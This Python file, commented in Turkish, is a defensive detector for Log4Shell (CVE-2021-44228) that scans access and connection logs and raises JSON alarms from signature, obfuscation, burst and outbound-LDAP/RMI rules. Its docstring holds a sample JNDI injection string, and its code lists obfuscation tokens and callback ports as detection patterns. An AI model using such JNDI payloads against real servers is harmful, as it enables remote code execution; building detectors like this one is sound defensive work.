#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
detector.py — Log4Shell (CVE-2021-44228) Tespit Araci
=====================================================

Amac
----
Bu arac SAVUNMA (purple team / tespit muhendisligi) amaclidir. Hicbir saldiri
gerceklestirmez. Yalnizca bir web sunucusunun HTTP erisim loglarini ve giden
baglanti kayitlarini okuyup, Log4Shell sömürüsüne ait izleri (IoC + davranis)
JSON alarm olarak uretir.

Veri kaynaklari
---------------
1. HTTP erisim logu (combined log format)  -> --input
   Ornek satir:
   1.2.3.4 - - [10/Dec/2021:13:45:30 +0000] "GET / HTTP/1.1" 200 1534 "-" "${jndi:ldap://1.2.3.4:1389/x}"
2. Giden baglanti logu (opsiyonel)          -> --conn
   Ornek satir:
   2021-12-10T13:45:31Z java 172.20.0.2 172.20.0.9 1389 TCP

Kurallar (en az 3 istendi; burada 4 tane var)
---------------------------------------------
  1) jndi_signature      -> IMZA tabanli   (T1190)  : loglarda acik "${jndi:...}" kalibi
  2) jndi_obfuscation    -> IMZA tabanli   (T1190)  : gizlenmis/encode edilmis jndi varyantlari
  3) jndi_burst          -> ESIK tabanli   (T1190)  : tek kaynaktan kisa surede cok jndi denemesi (tarama)
  4) outbound_ldap_rmi   -> DAVRANIS tabanli (T1190): uygulama surecinden beklenmeyen giden LDAP/RMI

Alarm JSON alanlari (yonergede istenen format)
----------------------------------------------
  timestamp, source, rule_name, attack_technique, severity, evidence

Kullanim
--------
  python detector.py --input sample_data/attack_access.log
  python detector.py --input sample_data/attack_access.log --conn sample_data/attack_conn.log
  python detector.py --input sample_data/attack_access.log --pretty
  python detector.py --input sample_data/attack_access.log --out alarms.json
"""

from __future__ import annotations

import argparse
import json
import re
import sys
import urllib.parse
from dataclasses import dataclass, asdict
from datetime import datetime, timezone
from typing import Iterable, Optional


# ---------------------------------------------------------------------------
# Yardimci veri yapilari
# ---------------------------------------------------------------------------

@dataclass
class Alarm:
    """Tek bir tespit alarmi. Yonergedeki zorunlu alanlari tasir."""
    timestamp: str          # olayin zamani (ISO 8601)
    source: str             # verinin kaynagi (dosya:satir)
    rule_name: str          # tetiklenen kural adi
    attack_technique: str   # MITRE ATT&CK teknik kimligi
    severity: str           # low | medium | high | critical
    evidence: str           # kanit: ilgili ham satir / paket ozeti


# LDAP / RMI icin tipik portlar. Uygulama sunucusunun bu portlara
# disari dogru baglanti kurmasi Log4Shell callback'inin guclu isaretidir.
CALLBACK_PORTS = {389, 636, 1389, 1088, 1098, 1099, 3268, 8180, 8888}

# Uygulama sunucusuna ait surec adlari (giden baglanti davranisi icin).
APP_PROCESSES = {"java", "javaw", "tomcat", "catalina", "jvm", "app"}


# ---------------------------------------------------------------------------
# Normalizasyon (gizleme/encode cozme) — obfuscation kuralinin kalbi
# ---------------------------------------------------------------------------

# Log4j "lookup" sarmalayici belirteclari. Gizlemede saldirgan 'jndi' kelimesini
# bu lookup'larla parcalar: ${${lower:j}ndi:...} , ${${::-j}${::-n}...} gibi.
# Bu belirticleri ve suslu parantezleri temizleyince 'jndi' yeniden ortaya cikar.
_LOOKUP_TOKENS = [
    "${lower:", "${upper:", "${::-", "${env:", "${sys:",
    "${main:", "${base64:", "${date:", "${java:", "${ctx:",
]

_LITERAL_JNDI = re.compile(r"\$\{[^}]*jndi", re.IGNORECASE)

# Acik gizleme/encode isaretleri (satirin obfuscation oldugunu gosterir).
_OBFUSCATION_MARKERS = [
    "${lower:", "${upper:", "${::-", "${env:", "${sys:",
    "${base64:", "${main:", "${date:", "${java:",
    "%24%7b",   # URL-encoded "${"
    "%2524%257b",  # cift URL-encode
]


def _url_decode_twice(text: str) -> str:
    """Tek ve cift URL-encode denemelerini cozer."""
    once = urllib.parse.unquote(text)
    twice = urllib.parse.unquote(once)
    return twice


def normalize_log4j(text: str) -> str:
    """
    Gizlenmis bir ifadeyi okunabilir hale getirir.
    Ornek: '${${lower:j}ndi:${lower:l}dap://h/x}' -> 'jndi:ldap://h/x'
    Not: Bu tam bir Log4j yorumlayici degildir; yalnizca TESPIT icin
    yeterli olacak kadar sadelestirir.
    """
    s = _url_decode_twice(text)
    low = s.lower()
    # lookup belirteclerini (kucuk harfe duyarsiz) temizle
    for tok in _LOOKUP_TOKENS:
        # orijinal buyuk/kucuk harf karisimini korumak icin yer yer temizle
        idx = low.find(tok)
        while idx != -1:
            s = s[:idx] + s[idx + len(tok):]
            low = s.lower()
            idx = low.find(tok)
    # kalan suslu parantezleri ve lookup acilislarini kaldir
    s = s.replace("}", "").replace("${", "")
    return s


def has_literal_jndi(text: str) -> bool:
    """Ham metinde (bir kez url-decode edilmis) acik '${...jndi' var mi?"""
    return bool(_LITERAL_JNDI.search(urllib.parse.unquote(text)))


def looks_obfuscated(text: str) -> bool:
    """Metin bilinen gizleme/encode isaretlerinden birini tasiyor mu?"""
    low = text.lower()
    return any(m.lower() in low for m in _OBFUSCATION_MARKERS)


def resolves_to_jndi(text: str) -> bool:
    """Normalize edildiginde 'jndi' ortaya cikiyor mu?"""
    return "jndi" in normalize_log4j(text).lower()


# ---------------------------------------------------------------------------
# Log ayristiricilar (parsers)
# ---------------------------------------------------------------------------

# Combined log format:
# IP - - [10/Dec/2021:13:45:30 +0000] "GET /p HTTP/1.1" 200 1534 "ref" "ua"
_ACCESS_RE = re.compile(
    r'(?P<ip>\S+)\s+\S+\s+\S+\s+\[(?P<time>[^\]]+)\]\s+'
    r'"(?P<request>[^"]*)"\s+(?P<status>\d{3})\s+(?P<size>\S+)\s+'
    r'"(?P<referer>[^"]*)"\s+"(?P<ua>[^"]*)"'
)


def _parse_apache_time(raw: str) -> str:
    """'10/Dec/2021:13:45:30 +0000' -> ISO 8601. Cozemezse ham degeri doner."""
    try:
        dt = datetime.strptime(raw, "%d/%b/%Y:%H:%M:%S %z")
        return dt.astimezone(timezone.utc).isoformat()
    except ValueError:
        return raw


def parse_access_line(line: str) -> Optional[dict]:
    """Bir erisim log satirini sozluge cevirir. Eslesmezse None."""
    m = _ACCESS_RE.search(line)
    if not m:
        return None
    d = m.groupdict()
    d["timestamp"] = _parse_apache_time(d["time"])
    d["raw"] = line.rstrip("\n")
    # Butun denetlenecek alanlar (basliklar + istek yolu/parametreleri)
    d["fields"] = {
        "request": d["request"],
        "user_agent": d["ua"],
        "referer": d["referer"],
    }
    return d


def parse_conn_line(line: str) -> Optional[dict]:
    """
    Giden baglanti log satirini ayristirir.
    Beklenen alanlar: <iso_time> <proc> <src_ip> <dst_ip> <dst_port> <proto>
    """
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    parts = line.split()
    if len(parts) < 5:
        return None
    try:
        dst_port = int(parts[4])
    except ValueError:
        return None
    return {
        "timestamp": parts[0],
        "proc": parts[1],
        "src_ip": parts[2],
        "dst_ip": parts[3],
        "dst_port": dst_port,
        "proto": parts[5] if len(parts) > 5 else "TCP",
        "raw": line,
    }


# ---------------------------------------------------------------------------
# KURALLAR
# ---------------------------------------------------------------------------

def rule_jndi_signature(records: list[dict], source: str) -> list[Alarm]:
    """
    KURAL 1 — IMZA tabanli (T1190)
    Herhangi bir HTTP alaninda ACIK '${jndi:...}' kalibi arar.
    Gerekce: Log4Shell'in klasik, gizlenmemis imzasidir; en yuksek guven.
    """
    alarms = []
    for rec in records:
        for field_name, value in rec["fields"].items():
            if has_literal_jndi(value):
                alarms.append(Alarm(
                    timestamp=rec["timestamp"],
                    source=f"{source}:{rec['lineno']}",
                    rule_name="jndi_signature",
                    attack_technique="T1190",
                    severity="high",
                    evidence=f"[{field_name}={value!r}] src_ip={rec['ip']}",
                ))
                break  # ayni satirda bir kez yeter
    return alarms


def rule_jndi_obfuscation(records: list[dict], source: str) -> list[Alarm]:
    """
    KURAL 2 — IMZA tabanli (T1190)
    ACIK jndi YOK ama gizleme/encode ile 'jndi'ye cozulen satirlari yakalar.
    Gerekce: 1. kurali atlatmak icin ${lower:}, ${::-}, URL-encode gibi
    varyantlar kullanilir. Atlatma gununun en kritik kuralidir.
    """
    alarms = []
    for rec in records:
        for field_name, value in rec["fields"].items():
            if has_literal_jndi(value):
                continue  # bunu kural 1 yakalar
            if looks_obfuscated(value) and resolves_to_jndi(value):
                alarms.append(Alarm(
                    timestamp=rec["timestamp"],
                    source=f"{source}:{rec['lineno']}",
                    rule_name="jndi_obfuscation",
                    attack_technique="T1190",
                    severity="high",
                    evidence=(
                        f"[{field_name}={value!r}] "
                        f"normalized={normalize_log4j(value)!r} src_ip={rec['ip']}"
                    ),
                ))
                break
    return alarms


def rule_jndi_burst(records: list[dict], source: str,
                    threshold: int = 5, window_s: int = 60) -> list[Alarm]:
    """
    KURAL 3 — ESIK/DAVRANIS tabanli (T1190)
    Tek bir kaynak IP'den <window_s> saniye icinde <threshold> veya daha fazla
    jndi-benzeri istek gelirse 'tarama/kitlesel deneme' alarmi uretir.
    Gerekce: Log4Shell cikinca internette yayinci tarama botlari saniyeler
    icinde yuzlerce istek atti. Tekil imzadan farkli bir sinyaldir (yogunluk).
    """
    # jndi iceren (acik ya da gizli) satirlari IP'ye gore topla
    by_ip: dict[str, list[dict]] = {}
    for rec in records:
        hit = any(
            has_literal_jndi(v) or (looks_obfuscated(v) and resolves_to_jndi(v))
            for v in rec["fields"].values()
        )
        if hit:
            by_ip.setdefault(rec["ip"], []).append(rec)

    alarms = []
    for ip, recs in by_ip.items():
        times = []
        for r in recs:
            try:
                times.append(datetime.fromisoformat(r["timestamp"]))
            except ValueError:
                pass
        if len(recs) < threshold:
            continue
        # kayan pencere: herhangi window_s icinde threshold'u asan var mi
        times.sort()
        triggered = False
        if times:
            for i in range(len(times)):
                j = i
                while j < len(times) and (times[j] - times[i]).total_seconds() <= window_s:
                    j += 1
                if (j - i) >= threshold:
                    triggered = True
                    break
        else:
            # zaman cozulemediyse yalin sayiya bak
            triggered = len(recs) >= threshold
        if triggered:
            alarms.append(Alarm(
                timestamp=recs[0]["timestamp"],
                source=f"{source} (toplu)",
                rule_name="jndi_burst",
                attack_technique="T1190",
                severity="medium",
                evidence=(
                    f"src_ip={ip} {len(recs)} jndi istegi "
                    f"<= {window_s}s icinde (esik={threshold})"
                ),
            ))
    return alarms


def rule_outbound_ldap_rmi(conn_records: list[dict], source: str) -> list[Alarm]:
    """
    KURAL 4 — DAVRANIS tabanli (T1190 callback)
    Uygulama sureci (java vb.) disari dogru LDAP/RMI portuna baglaniyorsa
    alarm uretir. Bu, sömürünün BASARILI oldugunun en guclu kanitidir:
    saldirgan payload'u, zafiyetli sunucunun kendi disari cagri yapmasiyla yuklenir.
    Gerekce: HTTP imzasi atlatilsa bile callback davranisi kalir -> dayanikli kural.
    """
    alarms = []
    for rec in conn_records:
        if rec["dst_port"] in CALLBACK_PORTS and rec["proc"].lower() in APP_PROCESSES:
            alarms.append(Alarm(
                timestamp=rec["timestamp"],
                source=f"{source}:{rec['lineno']}",
                rule_name="outbound_ldap_rmi",
                attack_technique="T1190",
                severity="critical",
                evidence=(
                    f"proc={rec['proc']} {rec['src_ip']} -> "
                    f"{rec['dst_ip']}:{rec['dst_port']}/{rec['proto']} "
                    f"(beklenmeyen giden LDAP/RMI)"
                ),
            ))
    return alarms


# ---------------------------------------------------------------------------
# Calistirici
# ---------------------------------------------------------------------------

def _load(path: str, parser) -> list[dict]:
    """Dosyayi satir satir okuyup parser ile ayristirir, satir no ekler."""
    records = []
    with open(path, "r", encoding="utf-8", errors="replace") as f:
        for lineno, line in enumerate(f, start=1):
            rec = parser(line)
            if rec is not None:
                rec["lineno"] = lineno
                records.append(rec)
    return records


def run_detection(access_path: Optional[str] = None,
                  conn_path: Optional[str] = None,
                  threshold: int = 5,
                  window_s: int = 60) -> list[dict]:
    """
    Tum kurallari calistirir ve alarm sozluklerinin listesini doner.
    Testler bu fonksiyonu dogrudan cagirir.
    """
    alarms: list[Alarm] = []

    if access_path:
        access = _load(access_path, parse_access_line)
        alarms += rule_jndi_signature(access, access_path)
        alarms += rule_jndi_obfuscation(access, access_path)
        alarms += rule_jndi_burst(access, access_path, threshold, window_s)

    if conn_path:
        conns = _load(conn_path, parse_conn_line)
        alarms += rule_outbound_ldap_rmi(conns, conn_path)

    # zamana gore sirala (okunabilir cikti icin)
    out = [asdict(a) for a in alarms]
    out.sort(key=lambda a: a["timestamp"])
    return out


def _print_pretty(alarms: list[dict]) -> None:
    sev_order = {"critical": 0, "high": 1, "medium": 2, "low": 3}
    for a in sorted(alarms, key=lambda x: sev_order.get(x["severity"], 9)):
        print(f"[{a['severity'].upper():8}] {a['rule_name']:18} "
              f"{a['attack_technique']}  {a['timestamp']}")
        print(f"           kaynak : {a['source']}")
        print(f"           kanit  : {a['evidence']}")
        print()


def main(argv: Optional[list[str]] = None) -> int:
    p = argparse.ArgumentParser(
        description="Log4Shell (CVE-2021-44228) tespit araci — savunma amaclidir.")
    p.add_argument("--input", "-i", help="HTTP erisim logu (combined format)")
    p.add_argument("--conn", "-c", help="Giden baglanti logu (opsiyonel)")
    p.add_argument("--out", "-o", help="Alarmlari JSON dizi olarak bu dosyaya yaz")
    p.add_argument("--pretty", action="store_true",
                   help="Insan-okur ozet (JSON yerine)")
    p.add_argument("--threshold", type=int, default=5,
                   help="jndi_burst esigi (varsayilan 5)")
    p.add_argument("--window", type=int, default=60,
                   help="jndi_burst zaman penceresi/sn (varsayilan 60)")
    args = p.parse_args(argv)

    if not args.input and not args.conn:
        p.error("en az bir veri kaynagi verin: --input ve/veya --conn")

    try:
        alarms = run_detection(args.input, args.conn, args.threshold, args.window)
    except FileNotFoundError as e:
        print(f"[hata] dosya bulunamadi: {e.filename}", file=sys.stderr)
        return 2
    except (ValueError, OSError) as e:
        print(f"[hata] girdi okunamadi/gecersiz: {e}", file=sys.stderr)
        return 2

    if args.out:
        with open(args.out, "w", encoding="utf-8") as f:
            json.dump(alarms, f, ensure_ascii=False, indent=2)

    if args.pretty:
        _print_pretty(alarms)
    else:
        # Varsayilan: her alarm tek satir JSON (JSONL) — makineyle islenebilir
        for a in alarms:
            print(json.dumps(a, ensure_ascii=False))

    # ozet stderr'e (stdout'u temiz birakir)
    print(f"\n[ozet] {len(alarms)} alarm uretildi.", file=sys.stderr)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
